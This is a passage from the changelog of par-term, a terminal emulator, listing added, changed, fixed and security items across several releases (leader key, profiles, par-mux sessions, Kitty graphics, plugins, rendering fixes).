- **Leader key** (UX.md K4–K9a). `Cmd + B` on macOS and `Ctrl + Shift + B` on Linux and Windows arm a one-key table of window, tab, pane, and par-mux session actions, keyed after tmux: `c` new tab, `n` / `p` next and previous tab, `%` / `"` split, arrows focus, `z` zoom, `x` close the pane, `d` detach, and more. It works the same in local, attached par-mux, and tmux gateway tabs. After `leader_overlay_delay_ms` (400 ms) a which-key overlay lists every key with its action's live chord. The leader pressed twice sends the chord to the pane, *repeat* keys (arrows, `o`) stay armed, and `Escape` or `leader_timeout_ms` (2 s) cancels. With a tmux gateway connected, the tmux prefix arms the same table and tmux's own prefix keys still run in tmux. `leader_vim_keys` adds `h j k l` / `H J K L`. See [Leader Key](docs/features/LEADER_KEY.md).
- **Leader Key settings page** (Settings › Keys › Leader Key): record or turn off the leader chord (conflict-checked), set its timeout and overlay delay, and toggle the vim keys. The timing and vim controls are disabled while the leader is off.
- **The profile editor's Keyboard Shortcut field is a recorder** (PR3). **Record** captures a chord and **Clear** removes it; Done writes the profile's one `open_profile:<id>` binding, replacing any previous chord, after a conflict check against every other binding.
- **Open Profiles… launcher** (UX.md PR1). One keyboard-first list for every profile, on `Cmd+O` (macOS), the tab bar chevron, and the Profiles menu: type to filter by name or tag (or click a tag chip); `Enter` opens a new tab, `Shift+Enter` a new window, `Cmd+D` / `Cmd+Shift+D` split right / down running the profile, `Cmd+Enter` gives the active tab the profile; `Ctrl+Space` marks rows to open several at once. Rows show each profile's live shortcut and a dynamic marker, and a right-click menu offers Open in…, Edit Profile…, and Duplicate. See [Profiles](docs/features/PROFILES.md#open-profiles).
- **Profile registry actions** (PR3): `open_profile:<id>`, `open_profile_window:<id>`, `split_profile:<id>:right|down`, and `set_tab_profile:<id>`, plus `manage_profiles`, `edit_tab_profile`, `toggle_tab_profile_pin`, and `toggle_profiles_panel`. The command palette lists Open Profile, Open Profile in New Window, Split with Profile, and Change Tab Profile rows for every profile (PR4).
- **Which profile a tab runs is visible** (PR5): a tab remembers its profile and hovers it as `Profile: X` (or `Profile: X (auto: host h)`); a **Profile** status-bar widget (off by default); `\(tab.profile_name)` for badges and status-bar formats; **Change Profile…** and **Pin / Unpin Profile** on the tab context menu.
- **Automatic profile switching is announced and controllable** (PR6): every switch shows a toast with **Undo**; a pinned tab never switches; background tabs are evaluated too, and a profile command a background switch queues runs in that tab, not the active one.
- **Profile actions in the menu bar** (MN1): **Session › Edit Tab's Profile...** and **Session › Pin Profile** (checked while the active tab is pinned) act on the active tab, and **View › Profiles Panel** (checked while open) shows the pinned drawer. **Profiles › Manage Profiles...** now runs the `manage_profiles` action, so it can be rebound and follows the same dialog guard as other actions.
- **par-mux workspace ops in the session picker.** The daemon groups sessions into workspaces (daemon › workspace › session › window › pane), and the picker now drives that layer: a **Workspaces** subsection per daemon with the active workspace marked and its session count, **Switch / Rename / End** per workspace, and a per-daemon **New** prompt; session rows carry their owning workspace. Switching this window's own daemon follows the daemon's resumed session through the ordinary attach flow, and `%workspaces-changed` keeps the picker and palette fresh. See [MUX.md](docs/features/MUX.md).
- **Profiles switch on par-mux attach** — a profile's new `mux_session_patterns` list (mirroring `tmux_session_patterns`, with parent-profile inheritance) applies the profile when a window attaches to a matching session, from the session picker, profile auto-connect, and launch auto-attach alike. The switch targets the attached tab, honors the pin guard (an explicitly opened profile is never overridden), and is announced with **Undo** like every other automatic switch. See [Profiles](docs/features/PROFILES.md).

### Changed

- **Background-shader toggle moved to `Ctrl + Alt + B` on Linux and Windows** (UX.md D3), freeing `Ctrl + Shift + B` for the leader. A saved config still binding the old chord is moved on load when the new one is free. See [Migration](docs/guides/MIGRATION.md#v0480--leader-key).
- **The tab bar's "New Tab" profile window is gone** (MD2). The chevron next to `+` and `new_tab_shortcut_shows_profiles` now open Open Profiles. The Assistant Panel entry that window carried stays on its keybinding and the View menu.
- **The profile drawer is the launcher pinned to the window edge** (PR2): the same list, keys, and actions; the terminal reflows beside it instead of being covered; it takes keys only while its filter has focus and closes on `Esc`.
- **Per-profile shortcuts are keybindings** (MD3). Each profile's `keyboard_shortcut` is migrated once, on first launch, to an `open_profile:<id>` binding with the same chord, and cleared. They fire through the keybinding registry, so `Cmd+1`-style chords that never worked now do, and conflicts are checked. See [Migration](docs/guides/MIGRATION.md#v0480--profile-shortcuts-and-the-open-profiles-launcher).
- **A profile's badge follows its tab** (B60): switching tabs switches badges, and reverting an automatic switch restores the tab's own.

- **Default shortcuts aligned with iTerm2** (UX.md 3.3a). On macOS: `Cmd+D` splits right and `Cmd+Shift+D` splits down; `Cmd+W` closes the focused pane, then the tab, then the window, and `Cmd+Opt+W` closes the tab; `Cmd+Ctrl+Arrow` resizes and `Cmd+Opt+Shift+Arrow` swaps panes; `Cmd+Opt+Shift+[ / ]` moves tabs; `Cmd+Shift+T` reopens a closed tab; `Cmd+Shift+;` opens command history (`Cmd+R` goes back to the shell); `Cmd+Shift+P` opens the command palette and `Cmd+O` the profile drawer; `Cmd+Ctrl+S` opens the tmux session picker; `Cmd+Shift+Up/Down` jumps between marks; `Cmd+Ctrl+F` toggles fullscreen. Linux and Windows apply the same letters with `Ctrl+Shift` / `Ctrl+Alt`: `Ctrl+Shift+E` / `Ctrl+Shift+O` split right / down, `Ctrl+Shift+W` closes the pane (cascading), `Ctrl+Alt+W` closes the tab, and `Ctrl+Shift+P` opens the palette. Previous chords stay as aliases where nothing else took them. Saved configs keep every chord they already bind; see [Migration](docs/guides/MIGRATION.md#v0480--default-shortcuts-aligned-with-iterm2).
- **Split actions renamed `split_right` / `split_down`** (UX.md T7), named for where the new pane goes. `split_vertical` and `split_horizontal` in a saved config are migrated on load and still dispatch as aliases.
- **The F1 help panel shows your live bindings** (UX.md K6) instead of a hard-coded list, and gains window, tab, pane, and session sections.

- **Closing the last attached par-mux tab now asks before ending the session** (UX.md M1). The close key, tab-bar close, and menu close on the only tab still attached to a daemon session open a dialog: **Detach (Keep Running)** (the default) drops the attach and leaves the session in `par-mux list-sessions`, **End session** kills every window and pane in the session, and Cancel keeps the tab. Before, the close silently sent `kill-window`, and the daemon deleted the emptied session — losing every pane in it. A close that leaves another mux tab mapped still kills just that window without asking. End session is implemented as a kill-window per window the client maps, because the daemon's `kill-session` command is not in the published core pin yet; a daemon window dropped by `max_tabs` overflow would survive it.

- **Closing a par-mux tab's last pane now hides the tab instead of dropping it** (UX.md D7/M4). The daemon window keeps running with its window↔tab mapping live, so daemon layout pushes and roster rows keep working instead of finding a dead tab. Reopen Closed Tab (Cmd+Z) re-shows the hidden tab through a typed undo entry, and selecting an agent-roster row whose pane lives in the hidden tab re-shows it. When the hidden tab was the only tab, the window closes instead (the detach shape) and the daemon window survives it. A tab whose panes have all exited (held by the daemon) is not hidden: the close ends its daemon window with `kill-window`, or opens the last-tab dialog when it is the session's only window. The roster jump also now lands on the right tab: its index was computed 0-based over all tabs and fed to the 1-based visible-tab switch (UX.md M13/B5).

- **Close-safety defaults aligned with iTerm2** (UX.md D6): `prompt_on_quit` is now `true`, the new `confirm_close_multiple_tabs` (also `true`) asks before closing a window that holds more than one tab, and `session_undo_preserve_shell` is now `true`, so Reopen Closed Tab restores the closed tab's live processes within the 5 s undo window instead of a fresh shell. A single-tab window closes silently — the undo window is the safety net. Configs that already set these keys keep their values; only absent keys pick up the new defaults. `confirm_close_running_jobs` (still `false`) and the undo timeout (still 5 s) are unchanged, and attached par-mux tabs keep their dialogs.

- **Core bumped to `par-term-emu-core-rust` 0.59.** The 0.58.1+ daemon wire is workspace-aware, and the client reads session status through the capability-gated `client-snapshot v1` when the daemon advertises it, falling back to the per-fact `list-sessions` query on any older daemon. (0.55 removed the deprecated `Terminal` screenshot/benchmark forwarders; par-term had zero call sites.)

- **The menu bar follows iTerm2** (UX.md MD1, 21.2): **Shell**, **Edit**, **View**, **Session**, **Profiles**, **Window**, **Help** replace File, Tab, Pane, and the old Session menu, and every bindable action now has a menu home. Each item runs the same action as its shortcut and shows that action's current chord; rebinding or unbinding a chord (Settings, F5, or an edit to `config.yaml`) rebuilds the menu, so an unbound chord is released to the shell instead of being kept by the menu. Toggles show checkmarks; pane items are disabled with one pane, **Shell > Session** is disabled until the window is attached to a par-mux or tmux session, moving a tab attached to a par-mux session is disabled with the reason in the label, **Window > Tab > Tab 1–9** show the tab titles, and **Window > Arrangements > Restore** lists saved arrangements. The Linux in-app menu shows the same menus, state, and chords. While a dialog or text field owns the keyboard, the macOS menu steps aside: only Copy, Paste, Select All, Quit, F1–F3, and the open panel's own shortcut stay active, so a menu shortcut no longer runs behind a dialog.

- **Keyboard encoding now comes from the core's shared encoder** (ENH-028). `par-term-input` maps each winit key event onto `par-term-emu-core-rust`'s `keyboard::encode_key_with`, so par-term and other core frontends send the same bytes. Two sequences change. Home and End under application cursor mode (DECCKM) now send `ESC O H` / `ESC O F` instead of `ESC [ H` / `ESC [ F`, matching the `xterm-256color` terminfo par-term advertises, xterm, and iTerm2. Alt+Space now applies the Option-key mode like every other Alt+key: `ESC SP` in Esc mode (the default), `0xA0` in Meta mode, and a plain space in Normal mode; Ctrl+Alt+Space likewise sends `ESC NUL` in Esc mode. `par-term-input`'s `update_option_key_modes` and the `left_option_key_mode` / `right_option_key_mode` fields are replaced by `InputHandler::key_options` (a `KeyEncodeOptions`, built with `key_encode_options`).


- **Sub-crate versions**: `par-term-config` 0.15.0, `par-term-input` 0.2.0, `par-term-keybindings` 0.2.0, `par-term-scripting` 0.2.1, `par-term-terminal` 0.6.1, `par-term-tmux` 0.3.0, `par-term-render` 0.12.0, `par-term-mux` 0.3.0, `par-term-settings-ui` 0.19.0.
- **Render memory is bounded and reused.** Inline-image GPU textures now live under a 256 MiB byte budget evicted least-recently-used (the per-graphic count cap remains as a secondary bound), so a scrollback full of Sixel, iTerm2, or Kitty images no longer grows GPU memory without bound; evicted images re-upload on their next draw. Render instance buffers are also reused across window resizes instead of being reallocated wholesale.

### Fixed

- **Closing an attached par-mux tab asks first when a job runs in any of its panes.** The tab close checked the tab's own terminal, which for an attached tab is a hidden local shell that never runs the job, so the close sent `kill-window` and ended the job without asking. It now asks the daemon about every pane in the tab, the same way a pane close does (a connection of its own, one second for the whole tab, and a close held behind the confirmation when the daemon cannot answer). Choosing **Close Anyway** on the session's last attached tab still opens the Detach / End session / Cancel choice instead of ending the session.
- **Closing an attached par-mux pane no longer skips the running-job confirmation while a slow daemon command is in flight.** The check queued behind that command on the window's one daemon connection, gave up after 250 ms, and let the close go ahead unconfirmed. It now asks on a short-lived connection of its own, so the in-flight command cannot delay it. When the daemon still cannot answer within a second, the close is held behind the confirmation (saying the check could not be made) rather than skipped, and the event loop is never held longer than that.
- **Closing the last pane of the last tab with the close-pane shortcut closes the window** instead of leaving an empty window. The Shell menu's Close item uses the same pane-first cascade.
- **The macOS Window menu lists open windows.** It was registered with AppKit before the menu bar was installed, which AppKit ignores, so the window list and Bring All to Front never appeared.
- **Menu New Tab honors "New tab shortcut shows profiles"** on macOS and Windows (UX.md B10): the menu item runs the same action as the shortcut.
- **The Linux in-app menu stays reachable with the tab bar hidden** (UX.md MN4, B67): its `☰` button floats at the window's top-left, and `toggle_menu` opens it.
- **Editing keybindings in `config.yaml` while par-term runs takes effect** — the file-watcher reload updated the window's config but kept matching keys against the old bindings.
- **macOS brightness strobe on external displays** — a fully opaque window now uses an opaque Metal surface, so macOS draws it directly instead of blending every frame, and the Metal layer is tagged sRGB after every surface configure (wgpu 30 cleared the tag). The debug log records the layer's state after each configure. Colors on a display with a wide-gamut profile may look slightly different now that macOS color-matches the frame.
- **Mixed block-element glyphs (`▀▄█`) align on one pixel-snapped cell grid**, and snapped glyph quads are pixel-aligned, killing the hairline seams between Powerline-style cap glyphs.
- **IME CJK composition no longer wipes the icon fallbacks** — the first preedit rebuilt the font stack, dropping the nerd-font and braille fallbacks until the window was recreated (tab icons and spinner braille turned to tofu).
- **Nerd-font glyphs render everywhere they are used** — the session chip icon, agent and zoom status-bar badges, paste-special preview markers, the session-picker footer's arrow keys and which-key labels, and the Settings reorder buttons previously drew tofu on font stacks lacking those codepoints.
- **A pane whose child dies without producing output now closes its window** instead of lingering as an apparently-alive tab.
- **Interactive pane resize keeps the zoom** instead of unzooming, and an accepted daemon-side resize of a pane in a zoomed window re-asserts the zoom.
- **Closing a tab drops its daemon-pane owner entries**, so a follow-up attach or roster query can no longer route to the dead tab.
- **`send-keys` literal payloads are safe** — pure-literal runs pass `-l`, and literal runs split so key-name text is never pressed as keys.
- **The legacy-config migration skips when both the legacy and target locations hold a `config.yaml`**, instead of clobbering one with the other; `PAR_TERM_NO_MIGRATE` already opted out entirely.
- **The session directory treats an unknown-command workspace reply as unsupported** rather than erroring, so a newer client against an older daemon degrades to session rows.
- **The bundled `par-mux` daemon builds with the core's `mux-bin` feature** (the core's 0.58 rename would otherwise have staged a daemon without its binary entry point).


### Removed

- **The per-profile shortcut key layer** (B59), which matched shortcut strings in a fixed modifier order, ran after every other binding, and leaked memory on each unhandled key press.

- The macOS Metal-layer tuning that ran at startup and on display changes. It inspected the wrong layer, never took effect, and logged three warnings per display change.

---

## [0.47.0] - 2026-09-26

### Added

- **Crash triage** — a pane whose shell exits non-zero, a plugin that hits its restart cap, or a par-term run that panicked leaves a **Triage** row in the command palette. Activating it writes a markdown payload (exit status, process, last output lines) and launches your default agent on it. Capture is local and nothing is sent until you click. See [CRASH_TRIAGE.md](docs/features/CRASH_TRIAGE.md).
- **Agent launcher** — an `agents:` config list of launchable coding agents, edited under Settings → Snippets & Actions → Agents. Each entry gets a `Launch <name>` palette row, plus a labelled `(autonomous)` row when `autonomy_args` is set and `Launch Default Agent` for the default entry. In a par-mux tab a launch splits daemon-side. See [Agents (Launcher)](docs/CONFIG_REFERENCE.md#agents-launcher).
- **Rename panes** — right-click a pane title bar or bind `rename_pane` to give a pane a name that OSC and CWD title changes do not overwrite. Names persist for local panes and sync to the daemon for par-mux panes.
- **par-mux improvements** — mux tabs carry a link glyph in the tab bar; the agent roster shows **done/unseen** when an agent finishes until you view its pane; mux panes get par-term's shell environment (`TERM_PROGRAM`, `shell_env`, augmented `PATH`); the daemon learns the client's cell pixel size and theme colors so `CSI 14t/16t` and `OSC 10/11` answer correctly; tab operations map onto daemon windows (Cmd+T creates a daemon window, closing a tab kills it, moving a mux tab is blocked); clipboard copies sync into the daemon paste buffer; Claude, pi, and omp release their roster claim when the agent quits; and a window refuses to attach to the session it runs inside. See [MUX.md](docs/features/MUX.md).
- **Plugin `theme_changed` event** — plugins that subscribe receive the active theme's color tokens on start and whenever the theme changes. See [PLUGINS.md](docs/features/PLUGINS.md).
- **Synced agent-usage records** — `agent_usage_extra_records_dirs` adds more snapshot directories (for example a synced folder from another machine); records for the same agent merge to the widest values. See [AGENT_USAGE.md](docs/features/AGENT_USAGE.md).
- **par-term agent skill** — `skills/par-term/SKILL.md` teaches coding agents to drive par-term.

### Changed

- **Core bumped to `par-term-emu-core-rust` 0.53.** par-mux daemon fixes that reach par-term: a client no longer spawns a second daemon when a pre-0.52 daemon is still serving the legacy socket path (it attaches and the version check reports the mismatch), stopped daemons remove their socket file, pane spawn and persist capture no longer hold the tree lock (a slow shell rc no longer stalls every client), oversized control lines and hook report values are bounded, and a `send-keys` line with leading whitespace no longer panics the connection handler. The core's `screenshot` feature is now enabled explicitly, since 0.53 gates the renderer behind it.
- **Sub-crate versions**: `par-term-config` 0.14.6, `par-term-render` 0.11.3, `par-term-update` 0.5.2, `par-term-scripting` 0.2.0, `par-term-settings-ui` 0.18.0, `par-term-terminal` 0.6.0, `par-term-tmux` 0.2.0, `par-term-mux` 0.2.0.

### Fixed

- **Self-updater installs the native macOS build** — the updater preferred `par-term-macos-universal.zip` on every Mac, so Apple Silicon installs picked up x86_64 slices (including the bundled `par-mux`) and macOS 27 warned "App Update Required: this version of par-term includes a component that will not open in macOS 28". It now prefers the per-arch zip (`par-term-macos-aarch64.zip` / `-x86_64.zip`) and falls back to Universal only when a release lacks it. Existing installs that show the warning need one reinstall from the aarch64 zip or the Homebrew cask.
- **Dead keys and IME input reach the pane** — composed characters (Option+e then e, IME conversions) were dropped in every pane on macOS.
- **The copy-mode cursor is drawn where copy mode puts it**, including while scrolled back, instead of at the shell cursor.
- **Agent status-bar widgets are clickable in the left and center sections**, not only the right.
- **Plugins honor their restart cap when a respawn fails to spawn.**
- **The renderer no longer reconfigures the surface on every window move.**
- **par-mux client hardening** — input from snippets, triggers, scripts, paste (now bracketed and honoring `paste_delay_ms`), file drop, broadcast, SSH connect, and anti-idle reaches daemon panes; search, copy mode, the AI inspector, OSC 52, session logging, triggers, and focus reports read daemon pane output instead of the hidden local shell; two session windows no longer cross-route pane input; a hung daemon no longer freezes the UI per keystroke; detach and daemon death never block the UI thread; closing a mux tab's last pane closes the tab rather than the session; the restore placeholder tab and layout-less tabs close when appropriate; and agent-hook scripts deleted from under their registrations are restored at startup.
- **The `--no-default-features` build compiles again.**

### Security

- **Kitty graphics file media is gated (core 0.53)** — a program writing to the terminal can no longer make par-term read an arbitrary path with `t=f` or read-and-delete one with `t=t`. `t=t` now loads only kitty-spec temp files (`tty-graphics-protocol` in the name, under a temp root) and `t=f` is refused. Direct transmission (`t=d`, what `pt-imgcat --format kitty` sends), Sixel, and iTerm2 images are unaffected.

---

## [0.46.0] - 2026-09-24

### Added

- **Bundled par-mux daemon** — releases now ship the `par-mux` daemon next to par-term: the macOS `.app` carries it in `Contents/MacOS` (signed and notarized with the app), Linux and Windows releases add `par-term-bundle-*` archives containing both binaries, and `make install` stages it into `~/.cargo/bin`. `scripts/build-par-mux.sh` builds the daemon pinned to the Cargo.lock core version so client and daemon version stamps match at attach. The daemon is resolved next to the executable first, then on `PATH` (core ≥ 0.51), and a version-mismatched daemon is still surfaced on attach rather than silently used.
- **Command palette** — a summonable fuzzy launcher over every bindable action, with ranked subsequence matching, keyboard navigation, and live label curation. It owns its Escape via a key layer so palette keystrokes never reach the shell, registers itself as a modal so background panes stop reacting while it is open, and ships with **no default chord** — bind `toggle_command_palette` in `config.yaml` (see [Keyboard Shortcuts](docs/guides/KEYBOARD_SHORTCUTS.md)). The palette also hosts the agent roster picker and the detach-par-mux row described below.
- **Plugin system** — plugins are user scripts managed under Settings → Plugins: a plugin can contribute a status-bar **widget**, contribute **custom actions**, render a **panel** inside the Settings window, or draw a persistent **overlay** over the terminal (HUDs, dashboards, sticky notes — anchored or free-rect, opacity, markdown scenes; see below for interactivity), can subscribe to declared terminal events, and honors a manifest-declared restart policy. Distribution is git-backed: `par-term plugin add <git-url> | update | remove` on the CLI, with the same add/update/remove in the Settings UI, a trust surface that discloses declared event subscriptions, a schema editor for plugin settings, and a **Forget** button that clears a plugin's kept state after its source has gone missing. A clock example plugin ships as the reference; see [PLUGINS.md](docs/features/PLUGINS.md).
- **Interactive plugin overlays** — an overlay plugin whose manifest carries the `overlay.interactive` capability can push `interactive: true` overlays with **button**, **text_input**, and **list** widgets. Clicking an overlay focuses it (never on appear), Escape returns focus to the terminal, and while focused the plugin receives **semantic events only** over stdin (`click` / `text_changed` / `select` on its own widgets — never raw keys). Overlays sit below the built-in pane-hint mode in the focus stack, and `SetOverlay` updates are clamped to ~30 per second per plugin so a runaway plugin cannot spin the renderer.
- **Agent usage panel** — a status-bar widget and popup panel that summarize coding-agent usage (tokens/cost snapshots written by cooperating agents into a watched directory), with a refresh command, its own settings section, and full documentation in [AGENT_USAGE.md](docs/features/AGENT_USAGE.md).
- **Agent roster** — par-mux sessions can report what agents are running in their panes. par-term keeps a roster cache fed by a `list-agents` query plus `%agent-state-changed` pushes, renders it in a new **Agent Roster** status-bar widget (blocked-first summary, hover provenance, click opens the palette), and shows a roster **picker in the command palette** for jumping to an agent's pane. Updates never steal focus.
- **par-mux client** — a par-term tab or profile can attach to a [par-mux](https://github.com/paulrobello/par-mux) session: the profile editor has a separate **par-mux** section with `mux_session_name` and auto-attach settings independent of tmux, a fresh attach creates the session when missing, sessions survive detach and reconnect, and attach seeds the pane with the session's scrollback before live output. Enabled by default since the core library's 0.50 release ships its `mux` feature. See [MUX.md](docs/features/MUX.md).
- **par-mux hook installers** — `par-term install-mux-hooks` / `uninstall-mux-hooks` wire a session hook into Claude Code (merging into `~/.claude/settings.json`), Codex (`hooks.json` + a features flag), and Grok (an owned file under `~/.grok/hooks`) so those agents report their state into the par-mux roster; Windows variants ship as `.ps1` hooks using named pipes.
- **par-mux agent-state extensions** — `par-term install-mux-extensions` / `uninstall-mux-extensions` install extensions for pi and omp so their state (working / blocked / idle) feeds the agent roster directly instead of being scraped.
- **Agent-authored commands** — MCP clients and the built-in ACP agent can create, list, and delete commands at runtime (one YAML file per command under `<config_dir>/commands/`). New commands appear in the command palette and the CLI with no restart, and the Settings → Agent Commands section lets you edit or delete them. See [AGENT_COMMANDS.md](docs/features/AGENT_COMMANDS.md).
- **Asciicast v3 session logging** — `session_log_format: asciicast_v3` records sessions in asciicast v3 with graphics events, opt-in alongside the existing plain/html/asciicast formats.

### Changed

- **Core library `par-term-emu-core-rust` 0.48 → 0.51.** The core's `mux` feature is now published, so the par-mux client is on by default and the local core-vendoring machinery (`make with-local-core`) is retired. The core also brings DECSDM sixel display mode (`CSI ? 80 h/l`), numbered XTPUSHCOLORS/XTPOPCOLORS slots, Kitty placement cursor advance (with `C=1` suppression), par-mux daemon resolution that falls back to `PATH` after the executable's directory, and a macOS fix so a PTY child that exits before its output is read no longer loses that output.
- **New `par-term-mux` crate** is published alongside the other sub-crates; it owns the par-mux control-mode client.
- **The default log level is now `warn`** (was `info`), so runtime faults surface in the debug log without setting `RUST_LOG`. `--log-level` and config overrides behave as before.

### Fixed

- **The renderer no longer strobes after display changes.** Monitor plug/unplug or resolution changes could leave the swapchain presenting with a torn present mode; the renderer now detects the strobe signature and cycles the present mode to heal it.
- **macOS titlebar renders correctly again while window translucency is enabled.** The backing bar inserted for opacity now sits below the titlebar container instead of stacking over it, and its identifier is compared via a Rust string copy so debug builds no longer abort crossing the objc2 boundary.
- **The standalone settings window no longer panics on close** from consumed-but-unapplied egui texture deltas, and the profile editor's unsaved-changes marker is cleared when you save.
- **A debug log that cannot be opened is reported on stderr** instead of failing silently, and a `--log-level` override now actually reaches the log bridge's own gate. Test binaries write their debug log to a pid-suffixed path so concurrent test runs stop clobbering each other, and per-frame surface timeout/occluded messages are demoted to debug level.
- **par-mux client hardening** — a long tail of attach/reattach bugs: fresh-attach input now reaches the daemon pane (target resolution), reattach seeds are delivered through the app pane map, unfocused panes redraw again (generation bump on data), split keybindings split daemon-side, divider drags push resizes to the daemon, the daemon's focus push applies after layout, focused-pane detection no longer starves local tabs, paste and pane-close are routed daemon-side, mouse reports reach mouse-aware TUIs, the right-most pane's scrollbar is drawn in a reserved strip, reconnect-wrapped tabs are sized on creation, session names persist as mux (not tmux) names, session names the wire grammar cannot carry are rejected up front, profile-open attach runs off the event loop with visible failure, a **stale daemon** is surfaced on attach instead of failing mysteriously, the Windows transport uses named pipes (never AF_UNIX), and the `.ps1` hooks work on Windows PowerShell 5.1.

---

## [0.45.2] - 2026-09-19

Patch release: custom-action prefix keys now work when the follow-up is stored as a single-character keybinding, and occluded or skipped frames no longer corrupt egui chrome text. No new features. Sub-crate bumps: `par-term-config` 0.14.3 → 0.14.4, `par-term-settings-ui` 0.17.3 → 0.17.4 (actions tab), `par-term-render` 0.11.0 → 0.11.1 (egui texture deltas). No core-library change — `par-term-emu-core-rust` remains at 0.48.

### Fixed

- **Custom-action prefix key now arms when follow-ups are stored as single-character keybindings.** Prefix mode previously required an explicit `prefix_char` on at least one action, so a configured `custom_action_prefix_key` (for example `CmdOrCtrl+Alt+Z`) did nothing when the follow-up lived in `keybinding: "1"`. The prefix now treats an enabled single-character keybinding as the follow-up when `prefix_char` is unset; explicit `prefix_char` still wins, and chord keybindings are unchanged. When a prefix key is set, that single-character keybinding is not registered as a global shortcut, so it no longer steals the character from the shell. Prefix-char conflict checks and the actions-list badge also treat that keybinding as a prefix follow-up, and a persisted bare-key entry for it is dropped on load so the skip survives config round-trips.
- **Skipped frames no longer draw garbage tab and status-bar glyphs.** When a frame was occluded or the pane gather was skipped, the egui `TexturesDelta` was cleared without being applied, dropping font-atlas reallocations; later frames then tessellated with new atlas UVs against the old GPU texture. The overlay now applies set/free deltas on those paths before clearing (`Renderer::apply_egui_texture_deltas` in `par-term-render`).


---


## [0.45.1] - 2026-09-16

Patch release: the macOS 27 titlebar is opaque again, plus dependency maintenance. No new features; no sub-crate changes and no core-library change — `par-term-emu-core-rust` remains at 0.48.

### Fixed

- **The macOS titlebar is no longer transparent on macOS 27.** macOS 27 paints the titlebar from the window's background color when the window is non-opaque, and par-term creates every window with winit's `with_transparent(true)` (required for runtime opacity changes), which sets that color to clear — so the titlebar rendered fully transparent. `macos_metal::set_window_background_for_translucency` now restores `NSColor.windowBackgroundColor` unless per-pixel translucency is active (window opacity below 1.0, or a semi-transparent background image), keeping the desktop visible through translucent content as before. Applied at window creation and on both runtime config-change paths.

### Changed

- **`muda` 0.19 → 0.20 and `dirs` 6 → 7** with API migrations. muda 0.20's `Accelerator::new` takes `Modifiers` directly (12 call sites migrated) and no longer normalizes `META` to `SUPER`, so accelerators keep `META` verbatim. dirs 7 moves Windows `config_dir()` to Roaming AppData — the pre-dirs-7 `%LOCALAPPDATA%\par-term` location is now in config migration's legacy roots so existing Windows installs migrate instead of silently resetting.
- **Rust toolchain pinned to 1.98.1** (was 1.98.0); the minimum supported version stays at 1.98.
- **`cargo update` lockfile refresh** — 60 transitive bumps (smallvec 1.16.1, syn 3.0.5, ureq 3.4.2, zstd 2.1.0, …).

---

## [0.45.0] - 2026-08-30

Kitty graphics placement geometry ships end-to-end — the emulator core now honors the full crop/offset/footprint contract, the renderer sizes and clips placements by it, and `pt-imgcat --format kitty` sends native Kitty APCs — alongside recovery from macOS display changes (monitor plug/unplug without a window resize). Minor bump for the Kitty placement-geometry feature and the new `pt-imgcat` format. Sub-crate bumps: `par-term-render` 0.10.1 → 0.11.0 (Kitty placement geometry in the renderer), `par-term-terminal` 0.5.4 → 0.5.5 (inline-image payload diagnostics, patch). Core library `par-term-emu-core-rust` moves 0.46.0 → 0.48.0 (published on crates.io; brings stream-order APC processing, placement geometry, and order-independent delete resolution into the terminal).

### Added

- **`pt-imgcat --format kitty` — Kitty graphics protocol support in the shell helper.** The `--format` flag selects the inline image protocol (default `iterm2`). The `kitty` format sends `a=T,f=100,q=2` APCs chunked at 4096 base64 characters with `m=1`/`m=0` continuation, validates PNG input (auto-converts JPEG/GIF/WebP via `sips` on macOS or ImageMagick `convert` when available), maps cell-unit `--width`/`--height` to Kitty `c=`/`r=` (pixel units rejected with a clear error), and wraps APCs in tmux DCS passthrough with correctly doubled ESC bytes. iTerm2 behavior is unchanged for all image formats.
- **Inline-image payload diagnostics in `par-term-terminal`.** The image-upload boundary now emits bounded diagnostics, gated behind `log::log_enabled!`: first/middle/last RGBA samples and nonzero-alpha pixel counts of the uploaded payload — enough to tell a blank upload from a corrupt one without flooding the log. This is the whole of the `par-term-terminal` 0.5.5 patch bump.

### Fixed

- **macOS display changes now refresh terminal surfaces.** Global screen-parameter notifications are coalesced and routed through the event loop so CAMetalLayer and wgpu surfaces are reconfigured when a monitor is plugged in or removed without a window resize or DPI change.
- **`make bundle-install` now handles existing ACP bridges.** It recognizes an installed `@agentclientprotocol/claude-agent-acp`, migrates the deprecated `@zed-industries/claude-agent-acp` package, and reports unmanaged binary conflicts without overwriting them.
- **`pt-imgcat -` now works as stdin indicator.** A bare `-` previously matched the `-*` unknown-option pattern instead of being treated as the stdin file marker, producing "Unknown option: -". It now correctly reads from stdin.
- **Egui texture deltas are cleared on every exit path.** (`par-term-render/src/renderer/egui_render.rs`, `par-term-render/src/renderer/rendering.rs`). epaint 0.36 debug-asserts when a consumed `TexturesDelta` is dropped uncleared, and the un-applied set/free lists leak their GPU textures with it. The success path already cleared the delta; the surface-lost and error returns in `rendering.rs` now clear it too before propagating.
- **`make run-debug` / `make run-trace` now actually enable debug/trace logging.** They only set `RUST_LOG`, but a `log_level: error` in the user's config overrides `RUST_LOG` at startup, so both targets ran at error level regardless of the invocation. They now pass the `-- --log-level debug` / `-- --log-level trace` CLI flag after the binary, which takes precedence over the config.
- **Kitty APCs now process in stream order with interleaved cursor movements** (core `par-term-emu-core-rust` `src/terminal/apc_filter.rs`, `src/terminal/mod.rs`). The APC pre-filter previously collected all completed Kitty payloads and processed them after the entire passthrough byte stream was fed to the VTE parser, so `CSI row;col H` cursor moves emitted by clients like Herdr before each `a=p` placement were applied only after all placements had already been built — stacking every image slice at a single terminal position. The filter now records the passthrough offset at each APC completion and advances each intervening passthrough slice before building that graphic, so slices land at their intended consecutive rows.
- **Kitty placement geometry now honors the full graphics protocol contract** (core `par-term-emu-core-rust` `src/graphics/kitty.rs`, `src/graphics/mod.rs`). Source crop (`x=/y=/w=/h=`), destination pixel offsets (`X=/Y=`), and cell footprint (`c=/r=`) are parsed order-independently and preserved through `ImagePlacement` metadata. Omitted `c` or `r` axes are computed from the source-crop aspect ratio per the Kitty spec. Repeated `(image_id, placement_id)` pairs replace in place; retransmitting an existing image ID deletes all old placements (active, scrollback, virtual, animation) before storing new data.
- **Renderer honors Kitty placement geometry** (`par-term-render/src/graphics_renderer.rs`, `par-term-render/src/renderer/graphics.rs`). Regular graphics now size by the Kitty `c/r` cell footprint with per-axis aspect-ratio derivation when only one axis is specified, apply `X/Y` destination pixel offsets, map `x/y/w/h` source crop to normalized UV coordinates, and compute scroll clipping in signed pixel space (not integer rows) so a `Y` offset that shifts the top to a non-row-aligned position produces a sub-row clip. Zero-size crop intersections return zero-size output rather than a full-image fallback. Virtual placements (`U=1`) retain the existing placeholder-cell sizing path unchanged.

### Changed

